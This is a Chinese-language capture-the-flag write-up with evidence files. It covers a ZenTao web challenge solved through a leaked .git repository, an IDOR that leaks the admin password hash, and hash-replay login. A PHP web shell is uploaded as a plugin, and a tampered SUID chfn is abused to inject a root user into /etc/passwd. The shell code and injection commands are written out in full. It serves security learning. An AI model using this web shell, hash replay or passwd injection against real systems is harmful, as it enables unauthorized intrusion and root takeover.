===== note.md =====
# OOAA（WEB 1000）解题笔记
- 最终 flag：`flag{Brt8Z8MIsA6dIIHhVAUZq1TRA9J4I0r7}`（38 字符；平台提交 `is_pass=true`，score 989.05）
- 一句话：泄露 `.git` 拿测试账号 → `user.dynamic` IDOR 泄露 admin 的 md5 口令哈希 → 哈希重放登录 admin → 扩展插件上传 Getshell（www-data）→ 篡改版 SUID `/usr/bin/chfn` 的 GECOS 换行注入改 `/etc/passwd` 加 uid=0 用户 → `su pwn` 读 root-only `/flag`。
- 目标：`http://web-e2ffd81683.ccb.xctf.org.cn:80/`（Server: TinyFat/0.99.75 反代 → Apache/2.4.65 Debian，PHP 8.1.34，禅道 biz13.3）
## 第 0 步 压槽
| 槽位 | 内容 |
|---|---|
| 目标物 | root:root 0400 的 `/flag`（由 `/usr/local/bin/setflag.sh` 写入，www-data 不可读）与平台 flag |
| 入口分工 | `/.git` 泄露（凭据）→ `user.dynamic`（哈希泄露）→ 登录哈希重放（提权 admin）→ `extension.upload/install`（RCE）→ 篡改的 SUID `chfn`（本地提权 root） |
| 身份 | ztuser（id=2，qa）→ admin（id=1，超管）→ www-data（uid 33）→ pwn（uid 0） |
| 判据来源 | 登录回执 `{"status":"success"}` / `{"result":"success","locate":"\/"}`；`id` 输出 `uid=0(root)`；`cat /flag` 输出 `flag{...}` |
| 否定式说明 | 直接读 `/flag` 失败（0400 root）；`mysql LOAD_FILE('/flag')` 为 NULL；root 口令不在 git 历史里；容器内无 cron，PID1 只重启 mariadb/apache；`/opt/deploy/credentials.txt` 的 `WEB_PASS` 不是 root 口令，而是 SUID `chfn` 的认证口令 |
## 完整链路与复现命令
### 1. `/.git` 泄露 → ztuser 凭据
```powershell
# 目标回 302 到 /index.php?m=user&f=login，但静态 .git 可读
curl.exe -sS "http://<TARGET>/.git/HEAD"        # ref: refs/heads/master
curl.exe -sS "http://<TARGET>/.git/logs/HEAD"   # 两次提交：交接文档初版 / 安全整改:移除禅道账号明文口令
git clone http://<TARGET>/.git out/repo
git -C out/repo show 654a898278858472daca06ac2a632c80d22e8d59:docs/handover.md
# -> 禅道测试账号:ztuser / Zt#2026!user
git -C out/repo ls-remote / branch -a            # master(6ed11a06) + code-backup(43612983)
# code-backup 含整套 zentao biz13.3 源码（20153 文件），无更多口令；git fsck 无悬空对象
```
### 2. ztuser 登录（两个坑：Referer 与 t=json）
- 登录：先 `GET /index.php?m=user&f=login`，再 `GET /index.php?m=user&f=refreshRandom` 取 session rand，密码字段 = `md5(md5(明文) + rand)`，`POST /index.php?m=user&f=login&t=json`。
- 坑 1：POST 必须带同源 `Referer: http://<TARGET>/index.php?m=user&f=login`，否则框架 CSRF 过滤把 `$_POST` 清空（表现为一直返回登录页、tz=json 拿到登录页外壳）。
- 坑 2：视图类型变量是 `t`（`viewVar=t`），不是 `viewType`。
### 3. `user.dynamic` IDOR 泄露 admin 哈希
```
GET /index.php?m=user&f=dynamic&userID=1&t=json   （ztuser 会话即可）
# 返回 JSON 的 user 对象带 "password":"6e7651f2ca9cb8c84d58d73c88849d1f"
```
对照：`user&f=profile&userID=1` 会 `unset($user->password)`，而 `user&f=dynamic` 只把整个 `$user` 丢给视图，漏了 password/resetToken 等字段（resetToken 为空，未用到）。
### 4. 哈希重放登录 admin
`identifyUser()`：32 位密码参数时比较 `password == md5(user.password . session.rand)`，所以不需要明文：
- 新会话 `GET /index.php?m=user&f=refreshRandom` → rand（与随后登录共用 `zentaosid`）
- `POST /index.php?m=user&f=login`，表单：`account=admin&password=md5(6e7651f2ca9cb8c84d58d73c88849d1f + rand)&passwordStrength=3&verifyRand=<rand>&keepLogin=0&referer=/`
- 必须走非 json 视图的 POST 且 `passwordStrength=3`：若 `t=json` 或 GET 传参，`zen.php` 里 `passwordStrength` 取不到 3，`checkNeedModifyPassword()` 会置 `modifyPassword=1` 并把所有请求 302 到改密页；用 POST+strength=3 返回 `{"result":"success","locate":"\/"}`，`my.profile` 标题为「地盘-我的档案」。
### 5. admin → 扩展插件上传 Getshell（www-data）
自制插件 zip 结构（顶层目录 `ctf_flag_ext/`，首条目为目录项，pclzip 会据此剥离顶层路径）：
```
ctf_flag_ext/doc/en.yaml          # code/name/version/author/desc/license/type/zentaoVersion: all
ctf_flag_ext/www/data/c.php       # <?php if(isset($_GET['c'])){header('Content-Type: text/plain; charset=utf-8'); passthru($_GET['c']); exit;} echo 'SHELL READY'; ?>
```
- 上传：`POST /index.php?m=extension&f=upload`，multipart 字段 `files[]`，带同源 `Referer`（否则 `$_FILES/$_POST` 被清空）和 `X-Requested-With: XMLHttpRequest`。回 `{"result":"success","callback":{"name":"loadInModal","params":"...extension&f=install&extension=ctf_flag_ext"}}`。
- 安装：`GET /index.php?m=extension&f=install&extension=ctf_flag_ext&downLink=&md5=&type=&overridePackage=no&ignoreCompatible=yes&overrideFile=yes&agreeLicense=yes&upgrade=no`（参数按 URL 顺序绑定；`Referer` 指向 install）。页面「恭喜您，插件顺利的安装成功！」；`www/data/c.php` 被复制到 webroot → `GET /data/c.php?c=<cmd>` 以 www-data 执行命令。
- 先落地的 `/data/readflag.php` 读 `/flag` 得到空：`ls -la /` 显示 `-r-------- 1 root root 38 /flag`。
- 之后把插件升级成带 `c.php` 的版本（`upgrade=yes`）得到交互命令壳。
### 6. www-data → root：篡改的 SUID `/usr/bin/chfn`（关键 privesc）
- 异常文件：`/usr/bin/chfn` 只有 16912 字节、mtime Dec 3 10:22、md5 `eb8046e4f33376bdf8a141e08bb6eedf`，而 `chsh/gpasswd/passwd` 都是 50–118KB 的正常包文件；`strings` 出现 `Usage: chfn -h <gecos> <username>` / `Password:` / `/etc/passwd.tmp` / `rename`，编译单元 `chfn.c`。
- 逆向（objdump，`out/remote_chfn.bin`）逻辑：
  1. 解析 `-h <gecos>` 与 `<username>`；
  2. `getuid()!=0` 时强制 `getpwuid(getuid())->pw_name == username`，否则 `chfn: Permission denied.`（所以只能改 www-data 自己）；
  3. `getspnam(username)` + `getpass("Password: ")` + `crypt(input, sp_pwdp)` 校验口令 → 这就是 `/opt/deploy/credentials.txt`（root:www-data 0640）里 `WEB_PASS=Dep1oy#Web2026` 的用途（也对应注释「定时任务 su 到 web 服务账号执行部署」）；
  4. 遍历 `/etc/passwd` 找自己那行，写 `/etc/passwd.tmp`：先写从行首到「gid 后第 4 个冒号」的部分，再 `fputs(gecos)` 原样写入，再写原行第 5 个冒号起的后缀（`:home:shell\n`）；`stat` 取原 mode/uid/gid 后 `chmod/chown` 临时文件并 `rename` 覆盖 `/etc/passwd`。
  5. **漏洞点：gecos 的换行/冒号完全不过滤** → 可在 `/etc/passwd` 注入任意新行。
- 认证坑：`getpass()` 优先打开 `/dev/tty`；Apache 子进程继承了容器 PID1 的控制终端（pts/0），直接管道喂密码会卡在 `Password:` 直到超时。用 `setsid -w` 脱离控制终端后 `getpass` 回退读 stdin 管道。
- 注入命令（在 `/data/c.php?c=` 里以 www-data 执行；hash 用目标 php `crypt("pwnpass","$6$ctfpwn01$")` 现算）：
```sh
H=$(php -r 'echo crypt("pwnpass", "\$6\$ctfpwn01\$");')
G=$(printf 'x\npwn:%s:0:0:root:/root:/bin/bash\n#' "$H")
printf '%s\n' 'Dep1oy#Web2026' | setsid -w /usr/bin/chfn -h "$G" www-data
```
  被改写的 www-data 行与注入行（末尾 `#` 把原后缀 `:/var/www:/bin/bash` 注释掉）：
```
www-data:x:33:33:x
pwn:$6$ctfpwn01$vqRIMOZ3r9tKtHtbPRPHGiJwIjhYUheDMJY2kOF4dINJ/Hr/TX6N1zFkD0MgPS8NyDVLX7yiScotxm3nMyYtn.:0:0:root:/root:/bin/bash
#:/var/www:/bin/bash
```
- 读 flag：
```
printf 'pwnpass\n' | su pwn -c 'id; cat /flag'
# -> Password: uid=0(root) gid=0(root) groups=0(root)
#    flag{Brt8Z8MIsA6dIIHhVAUZq1TRA9J4I0r7}
```
## 脚本与证据路径（均相对 `new\ooaa\`）
| 路径 | 说明 |
|---|---|
| `exp/zt.py` | ztuser 登录（Referer/rand/t=json）helper；`solve_login.py`、`solve_login_probe*.py` 为登录排障过程 |
| `exp/solve_admin_login.py` | `user.dynamic` 泄露哈希 + 哈希重放登录 admin（POST+passwordStrength=3） |
| `exp/solve_full.py` | 端到端到 www-data RCE（ztuser→哈希→admin→扩展上传/安装→`/data/readflag.php`） |
| `exp/solve_rce2.py` | 升级插件落 `www/data/c.php` 命令壳 |
| `exp/shell_cmd.py` / `exp/run.py` / `exp/cmds*.txt` | 通过 `/data/c.php` 批量执行侦察与提权命令 |
| `exp/fetch_file.py` | base64 拖回 `/usr/bin/chfn` 等远程文件 |
| `exp/get_flag_evidence.py` | 最终 `su pwn -c 'id; cat /flag'` 取证 |
| `exp/solve_ooaa.py` | 单文件全链整合脚本（语法校验通过；stage5 对同一实例是一次性的，重跑需新实例） |
| `out/repo/`、`out/src/` | `git clone` 的暴露仓库与 code-backup 工作树 |
| `out/leak_user_dynamic_admin.json` | 泄露 admin password 哈希的原始 JSON |
| `out/admin_verify_profile.json` | 重放登录后 `my&f=profile` 证明 account=admin |
| `out/ext_upload_response.txt`、`out/ext_install_response.html` | 插件上传回执与安装成功页 |
| `out/readflag_output.txt` | www-data RCE 后 `id`/目录列表，证明 `/flag` 为 `-r-------- root root 38` |
| `out/remote_chfn.bin` | 篡改版 SUID chfn（16912B，md5 eb8046e4f33376bdf8a141e08bb6eedf） |
| `out/privesc_exploit2.txt` | chfn GECOS 注入 `rc=0` 与 `su pwn` 输出（uid=0 + flag） |
| `out/flag_raw_evidence.txt`、`out/FLAG.txt` | 最终原始回执与 flag |
## 坑表
| 现象 | 原因 | 改法 |
|---|---|---|
| POST 登录始终返回登录页，$_POST 看似为空 | `framework/base/router.class.php` 的 filterCSRF：无同源 Referer 时 `$_POST=$_FILES=[]` | 所有 POST 加 `Referer: http://<TARGET>/...` |
| `?viewType=json` 无效、返回 HTML | 视图参数是 `t`（`viewVar=t`） | 用 `&t=json` 或 XHR 头 |
| admin 登录后所有请求被重定向到改密页 | GET/`t=json` 登录时 `$this->post->passwordStrength` 为空→0，`checkNeedModifyPassword` 置 modifyPassword | 非 json 视图 `POST`，表单带 `passwordStrength=3` |
| 上传 multipart 被服务端当成空上传 | 同 CSRF 过滤清空 `$_FILES/$_POST` | upload 请求带同源 Referer + XHR 头 |
| `extension.install` 报错/不复制文件 | 参数按 URL 顺序绑定；zip 首条目必须是顶层目录项且包名=code | 按 `...&overridePackage=no&ignoreCompatible=yes&overrideFile=yes&agreeLicense=yes&upgrade=no` 顺序；zip 先写 `ctf_flag_ext/` 目录项 |
| `file_get_contents('/flag')` 空 | `/flag` 是 root:root 0400，RCE 仅为 www-data | 走 SUID chfn 提权后再读 |
| `printf 密码 | chfn -h ...` 卡死超时 | `getpass` 打开继承的 `/dev/tty`（pts/0）等待输入 | 用 `setsid -w` 脱离控制终端，使 getpass 回退读 stdin |
| 用 `WEB_PASS` 直接 `su root` 失败 | 它是 www-data 的密码，不是 root 的 | 只把它喂给 SUID chfn 的口令校验 |
## 结论
题眼是「运维交接」故事线：`.git` 历史里删掉明文口令但 v1 仍在 → 低权限测试账号 → `user.dynamic` 漏字段泄露 admin 哈希 → 登录协议本身接受 `md5(db_hash+rand)` 实现免明文重放 → admin 插件安装设计允许任意文件复制到 webroot → www-data；root 侧唯一的门是作者放的篡改 SUID `chfn`（只认 web 账号自己的密码 + GECOS 换行注入改 `/etc/passwd`），而这份密码正躺在 `/opt/deploy/credentials.txt`（group www-data 可读）里。flag 在 root-only `/flag`，最终 `su pwn` 后读出 `flag{Brt8Z8MIsA6dIIHhVAUZq1TRA9J4I0r7}`。
===== FLAG.txt =====
flag{Brt8Z8MIsA6dIIHhVAUZq1TRA9J4I0r7}
===== flag_raw_evidence.txt =====
$ printf '%s\n' 'pwnpass' | timeout 15 su pwn -c 'id; cat /flag' 2>&1
Password: uid=0(root) gid=0(root) groups=0(root)
flag{Brt8Z8MIsA6dIIHhVAUZq1TRA9J4I0r7}